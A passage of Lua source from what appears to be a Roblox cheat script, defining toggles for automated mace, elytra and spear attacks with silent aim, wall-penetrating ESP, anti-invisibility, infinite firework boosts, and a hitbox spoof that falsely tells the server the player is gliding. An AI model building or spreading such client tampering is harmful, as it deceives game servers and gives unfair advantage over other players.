["Fire Resistance"] = "fire_resistance",
["Speed Potion"] = "swiftness",
["Strength Potion"] = "strength",
}

CombatTab:Section({ Title = "Mace PVP" })

CombatTab:Toggle({
Title = "Auto Mace",
Desc = "While you fall (a wind charge works) the nearest player in reach is smashed with your best mace, aimed silently at them. A shielding player takes an axe hit first when you carry an axe. Not while gliding and never while you are using an item.",
Default = false,
Callback = function(val)
K.maceOn = val and true or false
end,
})

CombatTab:Toggle({
Title = "Auto Switch To Mace",
Desc = "Swaps to the mace for the hit and back to your previous slot in the same moment. Off: Auto Mace only works while you hold the mace.",
Default = true,
Callback = function(val)
K.maceSwitch = val and true or false
end,
})

CombatTab:Dropdown({
Title = "Auto Mace Priority",
Desc = "Smart: density mace for long falls, breach mace for short ones. Density or Breach: that mace first, the other one if it is missing.",
Values = {"Smart", "Density", "Breach"},
Value = "Smart",
Callback = function(option)
if type(option) == "table" then option = option[1] end
if option then K.macePriority = option end
end,
})

CombatTab:Toggle({
Title = "Mace Silent Aim",
Desc = "Aims the smash at the closest point of the player without turning your camera. Off: the swing uses the way you are looking.",
Default = true,
Callback = function(val)
K.maceSilent = val and true or false
end,
})

CombatTab:Toggle({
Title = "Mace Elytra Dive",
Desc = "Diving with an elytra above a player in reach: swaps your chestplate from the hotbar so you stop gliding and the smash can land.",
Default = true,
Callback = function(val)
K.maceElytraDive = val and true or false
end,
})

CombatTab:Section({ Title = "Elytra Mace" })

buildCartControls("ely", "Auto Ely Mace", "auto ely mace", "Auto ely mace",
"Look at a player and tap the button (or press the key): you launch with the elytra, climb with a firework, dive on them and smash them with your mace. Needs a mace in the hotbar, an elytra, and fireworks unless the boost method is Inf Firework Boost.",
CombatTab, {
noSection = true,
buttonText = "ELY MACE",
buttonTitle = "Ely Mace Button",
keyTitle = "Ely Mace Keybind",
lockTitle = "Lock Ely Mace Button",
afterToggle = function(tab)
tab:Dropdown({
Title = "Ely Mace Type",
Desc = "Chain: keeps hitting that player until they die or you tap the button again. Once: one smash, then it stops.",
Values = {"Chain", "Once"},
Value = "Chain",
Callback = function(option)
if type(option) == "table" then option = option[1] end
if option then K.elyType = option end
end,
})
tab:Dropdown({
Title = "Ely Mace Mode",
Desc = "Camera: your camera locks onto the player. Angle: the camera stays where it is and you still fly towards them.",
Values = {"Camera", "Angle"},
Value = "Camera",
Callback = function(option)
if type(option) == "table" then option = option[1] end
if option then K.elyMode = option end
end,
})
tab:Dropdown({
Title = "Elytra Mace Boost Method",
Desc = "Use Fireworks: boosts with fireworks from your hotbar. Inf Firework Boost: boosts without using any.",
Values = {"Use Fireworks", "Inf Firework Boost"},
Value = "Use Fireworks",
Callback = function(option)
if type(option) == "table" then option = option[1] end
if option then K.elyBoost = option end
end,
})
end,
})

buildCartControls("trident", "Trident Mace", "trident mace", "Auto trident mace",
"Look at a player and tap the button (or press the key): riptide up, riptide down on them, then smash with your mace. Needs a Riptide trident and a mace in the hotbar. Tap again to stop.",
CombatTab, {
buttonText = "TRIDENT MACE",
buttonTitle = "Trident Mace Button",
keyTitle = "Trident Mace Keybind",
lockTitle = "Lock Trident Mace Button",
afterToggle = function(tab)
tab:Dropdown({
Title = "Trident Mace Method",
Desc = "Camera: your camera moves up, then onto the player. Angle: the camera stays where it is, only the aim the game reads changes.",
Values = {"Angle", "Camera"},
Value = "Camera",
Callback = function(option)
if type(option) == "table" then option = option[1] end
if option then K.tmMethod = option end
end,
})
tab:Dropdown({
Title = "Trident Mace Mode",
Desc = "Chain: repeats on that player until they die or you tap again. Once: one dive, then it stops.",
Values = {"Chain", "Once"},
Value = "Chain",
Callback = function(option)
if type(option) == "table" then option = option[1] end
if option then K.tmMode = option end
end,
})
end,
})

CombatTab:Section({ Title = "Elytra Spear" })

buildCartControls("spear", "Elytra Spear", "elytra spear", "Elytra spear",
"Look at a player and tap the button (or press the key): you launch with the elytra, boost with a firework, fly out to the LEFT of them, come back and USE the spear on them at full speed (the spear hits harder the faster you are), fly on to the RIGHT, come back and use it again, left, right, until they die. Needs a spear and an elytra, and fireworks unless the mode is Infinite Rockets. Skips players under a roof or inside a web. Tap again to stop.",
CombatTab, {
noSection = true,
buttonText = "ELY SPEAR",
buttonTitle = "Elytra Spear Button",
keyTitle = "Elytra Spear Keybind",
lockTitle = "Lock Elytra Spear Button",
afterToggle = function(tab)
tab:Dropdown({
Title = "Elytra Spear Mode",
Desc = "Use Rockets: boosts with fireworks from your hotbar. Infinite Rockets: boosts without using any (the built-in infinite firework boost).",
Values = {"Use Rockets", "Infinite Rockets"},
Value = "Use Rockets",
Callback = function(option)
if type(option) == "table" then option = option[1] end
if option then K.spearMode = option end
end,
})
tab:Dropdown({
Title = "Elytra Spear Method",
Desc = "Camlock: your camera locks onto the player for the dive. Angle: the camera stays where it is and you still fly and jab towards them.",
Values = {"Camlock", "Angle"},
Value = "Camlock",
Callback = function(option)
if type(option) == "table" then option = option[1] end
if option then K.spearMethod = option end
end,
})
end,
})

MovementTab:Section({ Title = "Spear Lunge" })

buildCartControls("lunge", "Auto Lunge", "auto lunge", "Auto lunge",
"Takes out your spear, jabs, then switches to your wind charges after the lunge speed below. Needs a spear and wind charges in the hotbar.",
MovementTab, {
noSection = true,
buttonText = "LUNGE",
buttonTitle = "Lunge Button",
keyTitle = "Lunge Keybind",
lockTitle = "Lock Lunge Button",
afterToggle = function(tab)
tab:Slider({
Title = "Lunge Speed",
Desc = "Seconds between the spear jab and switching to the wind charge. Lower is faster.",
Step = 0.05,
Value = {Min = 0.05, Max = 1, Default = 0.1},
Callback = function(val)
K.lungeSpeed = val
end,
})
end,
})

UtilitiesTab:Section({ Title = "Potion Utils" })

buildCartControls("potion", "Auto Potion", "auto potion", "Auto potion",
"Throws your selected potions at your feet when you press the keybind or the button. It never throws by itself. Needs this on.",
UtilitiesTab, {
noSection = true,
buttonText = "POTION",
buttonTitle = "Auto Potion Button",
keyTitle = "Auto Potion Keybind",
lockTitle = "Lock Auto Potion Button",
})

K.potionDropdown = UtilitiesTab:Dropdown({
Title = "Use Potions",
Desc = "Which potions are thrown. Pick one or more.",
Values = {"Fire Resistance", "Speed Potion", "Strength Potion"},
Value = {},
Multi = true,
AllowNone = true,
Callback = function(options)
if type(options) ~= "table" then options = {options} end
for key in pairs(K.potionPick) do K.potionPick[key] = false end
for _, label in pairs(options) do
local id = K.POTION_LABELS[tostring(label)]
if id then K.potionPick[id] = true end
end
K.autosaveDirty = true
end,
})

K.autoGlideOn = false
K.infType = "Toggle"
K.windFeetOn = false
K.autoTotemOn = false
K.espName, K.espNameType = false, "Display Name"
K.espDist, K.espDistType = false, "Blocks"
K.espHealth, K.espHealthType = false, "Text"
K.espChar, K.espCharType = false, "Outline"
K.espItems = false
K.espRange = 120

MovementTab:Section({ Title = "Elytra Glide" })

MovementTab:Toggle({
Title = "Auto Elytra Glide",
Desc = "In the air with an elytra on your chest, you start gliding on your own while you fall.",
Default = false,
Callback = function(val)
K.autoGlideOn = val and true or false
end,
})

MovementTab:Section({ Title = "Elytra Boost" })

buildCartControls("inf", "Infinite Firework Boost", "infinite boost", "Infinite firework boost",
"The firework boost of a gliding elytra without using up fireworks. Toggle type: every time you glide the boost keeps itself running. Button type: each press of the button (or the key) gives one boost.",
MovementTab, {
noSection = true,
buttonText = "BOOST",
buttonTitle = "Inf Boost Button",
keyTitle = "Inf Boost Keybind",
lockTitle = "Lock Inf Boost Button",
afterToggle = function(tab)
tab:Dropdown({
Title = "Inf Boost Type",
Desc = "Toggle: automatic while gliding. Button: one boost per press.",
Values = {"Toggle", "Button"},
Value = "Toggle",
Callback = function(option)
if type(option) == "table" then option = option[1] end
if option then K.infType = option end
K.refreshCarts()
end,
})
end,
})
carts.inf.canShow = function() return K.infType == "Button" end

-- ===== Auto Firework (Utilities tab) =====
UtilitiesTab:Section({ Title = "Auto Firework" })

do
local FW = {method = "Smart Timer", pendingUntil = nil, lastFire = -100, lastWarn = 0}
K.fw = FW

local function isFireworkStack(item)
return kindOf(item) == "firework"
end

local function warnOnce(text)
if os.clock() - FW.lastWarn < 2 then return end
FW.lastWarn = os.clock()
notify("Auto Firework", text)
end

function FW.press()
local cart = carts.firework
if not cart or not cart.on then return end
if FW.method ~= "Button" then
warnOnce("Smart Timer fires by itself. Set the method to Button to use the key or button.")
return
end
FW.pendingUntil = Controller.tickCount + 10
end

local function onFireworkTick(state)
local cart = carts.firework
if not cart or not cart.on or not state or not isAlive() or not u116_queue then
FW.pendingUntil = nil
return
end
local tick = Controller.tickCount
local smart = FW.method == "Smart Timer"
local pressed = FW.pendingUntil ~= nil and tick <= FW.pendingUntil
if FW.pendingUntil and not pressed then FW.pendingUntil = nil end
if not pressed and not smart then return end
if K.sideJob() or K.elyTarget or Hands.using then return end
if not state.gliding then
if pressed then
FW.pendingUntil = nil
warnOnce("You need to be gliding!")
end
return
end
if smart and (tonumber(state.rocketTicks) or 0) > 0 then return end
if tick - FW.lastFire < 10 then return end
if K.pendingRestore or u116_queue.select or (tonumber(u116_queue.swaps) or 0) > 0
or (tonumber(u116_queue.attacks) or 0) > 0 or (tonumber(u116_queue.uses) or 0) > 0 then
return
end
local slot = findHotbarSlot(isFireworkStack)
if not slot then
FW.pendingUntil = nil
warnOnce("Put fireworks in your hotbar!")
return
end
local previous = Hands.inv.selected
if previous ~= slot then
u116_queue.select = slot
K.pendingRestore = {slot = previous, tick = tick + 1}
end
u116_queue.uses = (tonumber(u116_queue.uses) or 0) + 1
FW.lastFire = tick
FW.pendingUntil = nil
end

table.insert(Controller.beforeTick, math.min(8, #Controller.beforeTick + 1), K.guard("Auto Firework", onFireworkTick))

buildCartControls("firework", "Auto Firework", "auto firework", "Auto firework",
"Uses a firework from your hotbar while you glide. Smart Timer: a new firework as soon as the last one runs out. Button: one firework every time you press the keybind or button. Needs fireworks in the hotbar and an elytra glide.",
UtilitiesTab, {
noSection = true,
buttonText = "FIREWORK",
buttonTitle = "Firework Button",
keyTitle = "Firework Keybind",
lockTitle = "Lock Firework Button",
afterToggle = function(tab)
tab:Dropdown({
Title = "Firework Method",
Desc = "Smart Timer: fires by itself when the firework duration is done. Button: fires once per keybind or button press.",
Values = {"Smart Timer", "Button"},
Value = "Smart Timer",
Callback = function(option)
if type(option) == "table" then option = option[1] end
if option then
FW.method = option
FW.pendingUntil = nil
K.refreshCarts()
end
end,
})
end,
})
carts.firework.start = FW.press
carts.firework.canShow = function()
return UserInputService.TouchEnabled and FW.method == "Button"
end
Log("INFO", "feature registered: Auto Firework")
end

UtilitiesTab:Section({ Title = "Wind Charge" })

UtilitiesTab:Toggle({
Title = "Wind Charge At Feet",
Desc = "Every wind charge you throw goes to your feet instead of where you aim, and on the ground you jump at the same moment for a stronger launch.",
Default = false,
Callback = function(val)
K.windFeetOn = val and true or false
end,
})

-- ===== Character Hitbox (Utilities tab) =====
UtilitiesTab:Section({ Title = "Character Hitbox" })

K.glideSpoofOn = false
K.spoofOk, K.spoofErr = pcall(function()
local baseState = Net.state
if not K.spoofGlideWrapped then
K.spoofGlideWrapped = true
Net.state = function(p, ...)
if type(p) ~= "table" or K.glideSpoofOn ~= true or rawget(p, "gl") == true then
return baseState(p, ...)
end
if K.spoofGlideHold and K.spoofGlideHold() then
return baseState(p, ...)
end
local copy = {}
for k, v in pairs(p) do copy[k] = v end
copy.gl = true
return baseState(copy, ...)
end
end
end)
if not K.spoofOk then Log("ERROR", "character hitbox failed: " .. tostring(K.spoofErr)) end

UtilitiesTab:Toggle({
Title = "Small Hitbox",
Desc = "Makes your hitbox small: the server is told you are gliding in every state update, so you get the small gliding hitbox all the time.",
Default = false,
Callback = function(val)
K.glideSpoofOn = val and true or false
notify("Small Hitbox", K.glideSpoofOn and "ON" or "OFF")
end,
})

UtilitiesTab:Section({ Title = "Totem" })

UtilitiesTab:Toggle({
Title = "Auto Totem",
Desc = "When your totem of undying pops (or you have none in your offhand), a new one is moved into your offhand.",
Default = false,
Callback = function(val)
K.autoTotemOn = val and true or false
end,
})

-- ===== Invisibility Potion (Visuals tab) =====
VisualsTab:Section({ Title = "Invisibility Potion" })

do
local AV = {
on = false,
state = setmetatable({}, {__mode = "k"}),
hooked = setmetatable({}, {__mode = "k"}),
lastEffectCheck = 0,
probes = 0,
changeLogs = 0,
}
K.av = AV

local EFFECT_NAMES = {"invisibility", "invisible"}
-- the game hides players with LocalTransparencyModifier (WorldView.Visuals: bodyParts / armorParts / setLocalTransparency)
local HIDE_LTM = 0.95

local function rawHasInvisibility(raw)
if type(raw) ~= "string" or raw == "" then return false end
if K.statusEffects then
local ok, effects = pcall(K.statusEffects.decode, raw)
if ok and type(effects) == "table" then
for _, name in ipairs(EFFECT_NAMES) do
local e = effects[name]
if e and (type(e) ~= "table" or (e.ticks or 1) > 0) then return true end
end
return false
end
end
for _, name in ipairs(EFFECT_NAMES) do
if raw:find(name, 1, true) then return true end
end
return false
end

local function effectOn(char, player)
for _, holder in ipairs({char, player}) do
if holder then
local ok, raw = pcall(holder.GetAttribute, holder, "Effects")
if ok and rawHasInvisibility(raw) then return true end
end
end
return false
end

local function isLive(char)
return char:GetAttribute("Alive") ~= false and char:GetAttribute("Gamemode") ~= "spectator"
end

-- every part / decal the game can fade: body, skin parts, armor, held items, wings
local function trackable(obj)
if obj:IsA("BasePart") then return obj.Name ~= "HumanoidRootPart" end
return obj:IsA("Decal")
end

local function collect(char, st)
local list = {}
for _, obj in ipairs(char:GetDescendants()) do
if trackable(obj) then list[#list + 1] = obj end
end
st.list = list
st.dirty = false
end

local function headHidden(char)
local head = char:FindFirstChild("Head")
if not (head and head:IsA("BasePart")) then return false end
return head.LocalTransparencyModifier >= HIDE_LTM
end

local function reveal(char, st)
if st.dirty or not st.list then collect(char, st) end
if not st.logged then
st.logged = true
local bits = {}
for _, obj in ipairs(st.list) do
if #bits < 16 and obj:IsA("BasePart") then
table.insert(bits, obj.Name .. " ltm=" .. string.format("%.2f", obj.LocalTransparencyModifier) .. " t=" .. string.format("%.2f", obj.Transparency))
end
end
Log("INFO", "anti invisible: revealing " .. char.Name .. " effect=" .. tostring(st.effect) .. " Effects=" .. tostring(char:GetAttribute("Effects")) .. " parts: " .. table.concat(bits, " | "))
end
local list = st.list
local orig = st.orig
for i = 1, #list do
local obj = list[i]
if obj.Parent then
local cur = obj.LocalTransparencyModifier
if cur > 0.001 then
if orig[obj] == nil then orig[obj] = cur end
obj.LocalTransparencyModifier = 0
end
end
end
end

local function attrText(inst)
local bits = {}
local ok, attrs = pcall(inst.GetAttributes, inst)
if ok and type(attrs) == "table" then
for key, value in pairs(attrs) do
if #bits < 24 then table.insert(bits, tostring(key) .. "=" .. tostring(value):sub(1, 60)) end
end
end
table.sort(bits)
return table.concat(bits, " ")
end

local function watchAttrs(holder, label, st)
local ok, conn = pcall(function()
return holder.AttributeChanged:Connect(function(name)
if AV.changeLogs >= 20 then return end
local okGet, value = pcall(holder.GetAttribute, holder, name)
local text = okGet and tostring(value):sub(1, 80) or ""
local lname = tostring(name):lower()
if lname:find("effect", 1, true) or lname:find("invis", 1, true) or text:lower():find("invis", 1, true) then
AV.changeLogs = AV.changeLogs + 1
Log("INFO", "anti invisible change: " .. label .. " " .. tostring(name) .. "=" .. text)
end
end)
end)
if ok and conn then table.insert(st.conns, conn) end
end

-- diagnostics, capped: what the game exposes about other players, and any effect change on them
local function probe(char, player, st)
if AV.probes < 6 then
AV.probes = AV.probes + 1
Log("INFO", "anti invisible probe: " .. char.Name .. " char{" .. attrText(char) .. "} player{" .. attrText(player) .. "}")
end
watchAttrs(char, char.Name, st)
if not AV.hooked[player] then
AV.hooked[player] = true
watchAttrs(player, player.Name, st)
end
end

local function newState(char, player)
local st = {
effect = false,
active = false,
dirty = true,
logged = false,
list = nil,
orig = setmetatable({}, {__mode = "k"}),
conns = {},
}
AV.state[char] = st
local ok, conn = pcall(function()
return char.DescendantAdded:Connect(function() st.dirty = true end)
end)
if ok and conn then table.insert(st.conns, conn) end
probe(char, player, st)
return st
end

local function onAntiInvisFrame()
if not AV.on then return end
local now = os.clock()
local checkEffects = now - AV.lastEffectCheck >= 0.1
if checkEffects then AV.lastEffectCheck = now end
for _, player in ipairs(Players:GetPlayers()) do
if player ~= LP then
local char = player.Character
if char and isLive(char) then
local st = AV.state[char] or newState(char, player)
if checkEffects then st.effect = effectOn(char, player) end
-- latch: once a player is seen hidden, keep their parts revealed until they respawn
if not st.active and (st.effect or headHidden(char)) then
st.active = true
end
if st.active then
reveal(char, st)
end
end
end
end
end

local function releaseAll(restoreOriginals)
for char, st in pairs(AV.state) do
for _, conn in ipairs(st.conns or {}) do pcall(function() conn:Disconnect() end) end
if restoreOriginals then
-- the game only rewrites LocalTransparencyModifier when its own fade value changes, so put the hidden look back if the potion is still running
local player = Players:GetPlayerFromCharacter(char)
if player and effectOn(char, player) then
for obj, value in pairs(st.orig) do
if obj.Parent then pcall(function() obj.LocalTransparencyModifier = value end) end
end
end
end
AV.state[char] = nil
end
AV.hooked = setmetatable({}, {__mode = "k"})
end

pcall(function()
RunService:BindToRenderStep("CysenseAntiInvisible", Enum.RenderPriority.Last.Value, K.guard("Anti Invisible", onAntiInvisFrame))
end)

function K.antiInvisUnload()
AV.on = false
pcall(function() RunService:UnbindFromRenderStep("CysenseAntiInvisible") end)
releaseAll(true)
end

VisualsTab:Toggle({
Title = "Anti Invisible",
Desc = "Players under an invisibility potion show their character again, as if the potion did nothing. No chams or ESP are added.",
Default = false,
Callback = function(val)
AV.on = val and true or false
if not AV.on then releaseAll(true) end
end,
})
Log("INFO", "feature registered: Anti Invisible")
end

VisualsTab:Section({ Title = "Player ESP" })

VisualsTab:Toggle({
Title = "ESP Player Name",
Desc = "Shows the name above every other player.",
Default = false,
Callback = function(val) K.espName = val and true or false end,
})

VisualsTab:Dropdown({
Title = "ESP Name Type",
Values = {"Display Name", "Username", "Both"},
Value = "Display Name",
Callback = function(option)
if type(option) == "table" then option = option[1] end
if option then K.espNameType = option end
end,
})

VisualsTab:Toggle({
Title = "ESP Player Distance",
Desc = "Shows how far away every player is.",
Default = false,
Callback = function(val) K.espDist = val and true or false end,
})

VisualsTab:Dropdown({
Title = "ESP Distance Type",
Values = {"Blocks", "Studs"},
Value = "Blocks",
Callback = function(option)
if type(option) == "table" then option = option[1] end
if option then K.espDistType = option end
end,
})

VisualsTab:Toggle({
Title = "ESP Player Health",
Desc = "Shows the health of every player.",
Default = false,
Callback = function(val) K.espHealth = val and true or false end,
})

VisualsTab:Dropdown({
Title = "ESP Health Type",
Values = {"Text", "Hearts", "Both"},
Value = "Text",
Callback = function(option)
if type(option) == "table" then option = option[1] end
if option then K.espHealthType = option end
end,
})

VisualsTab:Toggle({
Title = "ESP Player Character",
Desc = "Marks the body of every player, also through walls.",
Default = false,
Callback = function(val) K.espChar = val and true or false end,
})

VisualsTab:Dropdown({
Title = "ESP Character Type",
Values = {"Outline", "Forcefield", "Chams"},
Value = "Outline",
Callback = function(option)
if type(option) == "table" then option = option[1] end
if option then K.espCharType = option end
end,
})

VisualsTab:Toggle({
Title = "ESP Player Items",
Desc = "Shows what every player holds and wears, with the durability of each piece.",
Default = false,
Callback = function(val) K.espItems = val and true or false end,
})

VisualsTab:Slider({
Title = "ESP Range",
Desc = "Players further away than this (in blocks) are not shown.",
Step = 10,
Value = {Min = 20, Max = 300, Default = 120},
Callback = function(val) K.espRange = val end,
})

do
local RS = game:GetService("ReplicatedStorage")
local Http = game:GetService("HttpService")
local ORIGINAL = "Original"
local running = true
local S = {weapon = {}, weaponDirty = false, pattern = nil, material = nil, skin = nil, drops = {}}

local shared = RS:FindFirstChild("GameShared")
local function load(...)
local node = shared
for _, name in ipairs({...}) do node = node and node:FindFirstChild(name) end
if not node then return nil end
local ok, result = pcall(require, node)
if ok and type(result) == "table" then return result end
Log("WARN", "skins: could not load " .. node.Name .. ": " .. tostring(result))
return nil
end

local Skins = load("Data", "Shop", "WeaponSkins")
local Store = load("Data", "Shop", "Store")

local function decode(raw)
if type(raw) ~= "string" or raw == "" then return nil end
local ok, value = pcall(Http.JSONDecode, Http, raw)
return ok and type(value) == "table" and value or nil
end

local function pick(option)
if type(option) == "table" then option = option[1] end
return option
end

local function addDropdown(title, values, onPick)
local element = VisualsTab:Dropdown({
Title = title,
Values = values,
Value = ORIGINAL,
Callback = function(option)
option = pick(option)
if option then onPick(option ~= ORIGINAL and option or nil) end
end,
})
return element
end

local function showOriginal(element)
local entry = element and K.entryByEl[element]
if entry then entry.value = ORIGINAL end
if element then
if not pcall(function() element:Select(ORIGINAL) end) then
pcall(function() element:Set(ORIGINAL) end)
end
end
K.autosaveDirty = true
end

local function refreshHands()
for _, callback in pairs(Hands.onChanged or {}) do
if type(callback) == "function" then task.spawn(pcall, callback) end
end
end

local serverRaw, written = nil, nil

local function applyWeapons(char)
local raw = char:GetAttribute("WSkins")
if raw ~= written then serverRaw = raw end
if next(S.weapon) == nil then
if written and raw == written then
char:SetAttribute("WSkins", serverRaw)
refreshHands()
end
written, S.weaponDirty = nil, false
return
end
if raw == written and not S.weaponDirty then return end
local value = decode(serverRaw) or {}
for kind, id in pairs(S.weapon) do value[kind] = id end
written = Http:JSONEncode(value)
S.weaponDirty = false
char:SetAttribute("WSkins", written)
refreshHands()
end

local armorRaw, armorWritten, armorKey = nil, nil, nil
local oldTrims = setmetatable({}, {__mode = "k"})

local TRIM_SLOTS = {head = true, chest = true, legs = true, feet = true}

local function trimValue(old)
old = type(old) == "table" and old or {}
return {S.pattern or old[1] or "sentry", S.material or old[2] or "gold"}
end

local function canTrim(slot, item)
return TRIM_SLOTS[slot] and type(item) == "table" and item.id ~= "elytra"
end

local function applyTrims(char)
local raw = char:GetAttribute("Armor")
if raw ~= armorWritten then armorRaw = raw end
if S.pattern == nil and S.material == nil then
if armorWritten and raw == armorWritten then char:SetAttribute("Armor", armorRaw) end
armorWritten, armorKey = nil, nil
for item, old in pairs(oldTrims) do
item.trim = old or nil
oldTrims[item] = nil
end
return
end
for slot, item in pairs(Hands.inv and Hands.inv.armor or {}) do
if canTrim(slot, item) then
if oldTrims[item] == nil then oldTrims[item] = item.trim or false end
item.trim = trimValue(oldTrims[item])
end
end
local key = tostring(S.pattern) .. "|" .. tostring(S.material)
if raw == armorWritten and key == armorKey then return end
local value = decode(armorRaw)
if not value then return end
for slot, item in pairs(value) do
if canTrim(slot, item) then item.t = trimValue(item.t) end
end
armorWritten, armorKey = Http:JSONEncode(value), key
char:SetAttribute("Armor", armorWritten)
end

local armorWatch, watched = nil, nil

local function watchArmor(char)
if watched == char then return end
if armorWatch then armorWatch:Disconnect() end
watched = char
armorWatch = char:GetAttributeChangedSignal("Armor"):Connect(function()
if running then pcall(applyTrims, char) end
end)
end

local assets = shared and shared:FindFirstChild("Assets")
local skinAssets = assets and assets:FindFirstChild("Skins")
local lookByName, ourLooks = {}, {}
local hidden = setmetatable({}, {__mode = "k"})
local originalAttrs = nil

for _, folderName in ipairs({"SkinLooks", "BotLooks"}) do
local folder = skinAssets and skinAssets:FindFirstChild(folderName)
for _, look in ipairs(folder and folder:GetChildren() or {}) do
lookByName[look.Name] = lookByName[look.Name] or look
end
end

local function appearanceFor(look, partName)
if look:IsA("SurfaceAppearance") then return look end
local match = look:FindFirstChild(partName, true)
if match then
if match:IsA("SurfaceAppearance") then return match end
local inside = match:FindFirstChildWhichIsA("SurfaceAppearance", true)
if inside then return inside end
end
return look:FindFirstChildWhichIsA("SurfaceAppearance", true)
end

local function restoreSkin(char)
for part, entry in pairs(ourLooks) do
if entry.clone then entry.clone:Destroy() end
ourLooks[part] = nil
end
for appearance, part in pairs(hidden) do
if part.Parent then appearance.Parent = part end
hidden[appearance] = nil
end
if char and originalAttrs and originalAttrs.char == char then
char:SetAttribute("Skin", originalAttrs.skin)
char:SetAttribute("CustomSkin", originalAttrs.custom)
end
originalAttrs = nil
end

local function applySkin(char)
local look = S.skin and lookByName[S.skin]
if not look then
if originalAttrs then restoreSkin(char) end
return
end
if not originalAttrs or originalAttrs.char ~= char then
originalAttrs = {char = char, skin = char:GetAttribute("Skin"), custom = char:GetAttribute("CustomSkin")}
end
if char:GetAttribute("Skin") ~= S.skin then char:SetAttribute("Skin", S.skin) end
if char:GetAttribute("CustomSkin") ~= nil then char:SetAttribute("CustomSkin", nil) end
for _, part in ipairs(char:GetDescendants()) do
if part:IsA("MeshPart") and part.Name:match("^Skin_") then
local entry = ourLooks[part]
if not entry or entry.name ~= S.skin or entry.clone.Parent ~= part then
if entry then entry.clone:Destroy() ourLooks[part] = nil end
local source = appearanceFor(look, part.Name)
if source then
entry = {name = S.skin, clone = source:Clone()}
ourLooks[part] = entry
end
end
if entry then
for _, child in ipairs(part:GetChildren()) do
if child:IsA("SurfaceAppearance") and child ~= entry.clone then
hidden[child] = part
child.Parent = nil
end
end
entry.clone.Parent = part
end
end
end
end

VisualsTab:Section({ Title = "Character Modification" })

local skinNames = {}
for name in pairs(lookByName) do table.insert(skinNames, name) end
table.sort(skinNames)
table.insert(skinNames, 1, ORIGINAL)
S.drops.skin = addDropdown("Change skin to", skinNames, function(value) S.skin = value end)
VisualsTab:Button({
Title = "Reset to original skin",
Callback = function()
S.skin = nil
showOriginal(S.drops.skin)
end,
})

local function trimList(source)
local list = {ORIGINAL}
for _, value in ipairs(source or {}) do table.insert(list, value) end
return list
end

S.drops.pattern = addDropdown("Change armor trims to", trimList(Store and Store.TRIM_PATTERNS), function(value) S.pattern = value end)
S.drops.material = addDropdown("Armor trim material", trimList(Store and Store.TRIM_MATERIALS), function(value) S.material = value end)
VisualsTab:Button({
Title = "Reset to original trims",
Callback = function()
S.pattern, S.material = nil, nil
showOriginal(S.drops.pattern)
showOriginal(S.drops.material)
end,
})

VisualsTab:Section({ Title = "Weapon Modification" })

local byType = {}
for _, piece in pairs(Skins and Skins.PIECE_BY_ID or {}) do
if type(piece) == "table" and piece.type and piece.set and piece.set.id then
byType[piece.type] = byType[piece.type] or {}
local label = tostring(piece.set.name or piece.set.id)
byType[piece.type][label] = piece.set.id
end
end

local order = {"sword", "axe", "pickaxe", "mace"}
local others = {}
for kind in pairs(byType) do
if not table.find(order, kind) then table.insert(others, kind) end
end
table.sort(others)
for _, kind in ipairs(others) do table.insert(order, kind) end

for _, kind in ipairs(order) do
local sets = byType[kind]
if sets then
local names = {}
for label in pairs(sets) do table.insert(names, label) end
table.sort(names)
table.insert(names, 1, ORIGINAL)
S.drops[kind] = addDropdown("Change " .. kind .. " skin to", names, function(value)
S.weapon[kind] = value and sets[value] or nil
S.weaponDirty = true
end)
VisualsTab:Button({
Title = "Reset " .. kind .. " skin",
Callback = function()
S.weapon[kind] = nil
S.weaponDirty = true
showOriginal(S.drops[kind])
end,
})
end
end

Log("INFO", "skins: " .. (#skinNames - 1) .. " character skins, weapon types: " .. table.concat(order, ",", 1, #order))
local folders = {}
for _, child in ipairs(skinAssets and skinAssets:GetChildren() or {}) do
local first = child:GetChildren()[1]
table.insert(folders, child.Name .. "=" .. #child:GetChildren() .. (first and (" (" .. first.ClassName .. ")") or ""))
end
Log("INFO", "skins: asset folders: " .. table.concat(folders, ", "))

local warned = {}
local function safe(label, fn, char)
local ok, err = pcall(fn, char)
if not ok and not warned[label] then
warned[label] = true
Log("ERROR", "skins " .. label .. ": " .. tostring(err))
end
end

task.spawn(function()
while running do
local char = game:GetService("Players").LocalPlayer.Character
if char then
safe("weapons", applyWeapons, char)
safe("armor watch", watchArmor, char)
safe("trims", applyTrims, char)
safe("character", applySkin, char)
end
task.wait(0.2)
end
end)

function K.skinsStop()
running = false
if armorWatch then armorWatch:Disconnect() end
S.weapon, S.pattern, S.material, S.skin = {}, nil, nil, nil
local char = game:GetService("Players").LocalPlayer.Character
if char then
pcall(applyWeapons, char)
pcall(applyTrims, char)
end
pcall(restoreSkin, char)
end
end

buildCartControls("web", "Auto Web", "auto web", "Auto web",
"Equips a web from your hotbar and places it at the feet of the chosen player, or on the wall at their head when a wall is within 1 block. Only players within 5 blocks.",
UtilitiesTab, {
lockTitle = "Auto Web Button Lock",
afterToggle = function(tab)
tab:Dropdown({
Title = "Auto Web Priority",
Desc = "Which player gets the web first.",
Values = {"Closest to crosshair", "Nearest person"},
Value = "Closest to crosshair",
Callback = function(option)
if type(option) == "table" then option = option[1] end
if option then K.webPriority = option end
end,
})
end,
})

-- ===== Web Escape (Utilities tab) =====
UtilitiesTab:Section({ Title = "Web Escape" })
K.webEscMethod = "Smart Escape"
buildCartControls("webesc", "Auto Web Escape", "auto web escape", "Auto web escape",
"Pearls you out of a web toward a safe spot 6 to 15 blocks away: solid floor, no web, no players, and a clear flight path. Smart Escape: automatic as soon as you are stuck in a web. Button: one escape per keybind or button press. Needs an ender pearl in the hotbar.",
UtilitiesTab, {
noSection = true,
buttonText = "WEB ESCAPE",
buttonTitle = "Web Escape Button",
keyTitle = "Web Escape Keybind",
lockTitle = "Lock Web Escape Button",
afterToggle = function(tab)
tab:Dropdown({
Title = "Web Escape Method",
Desc = "Smart Escape: pearls out by itself when you are inside a web. Button: pearls out when you press the keybind or button.",
Values = {"Smart Escape", "Button"},
Value = "Smart Escape",
Callback = function(option)
if type(option) == "table" then option = option[1] end
if option then
K.webEscMethod = option
K.refreshCarts()
end
end,
})
end,
})
carts.webesc.canShow = function()
return UserInputService.TouchEnabled and K.webEscMethod == "Button"
end

-- ===== Web Slowness (Utilities tab) =====
K.awOk, K.awErr = pcall(function()
UtilitiesTab:Section({ Title = "Web Slowness" })
local AW = {on = false, hooked = false}
K.aw = AW
local Physics, origOverlaps
local function hookPhysics()
if AW.hooked then return true end
local module = acquire("Physics", {"Physics", "Systems.Physics"}, function(m)
return type(rawget(m, "tick")) == "function" and type(rawget(m, "overlaps")) == "function"
and type(rawget(m, "newState")) == "function"
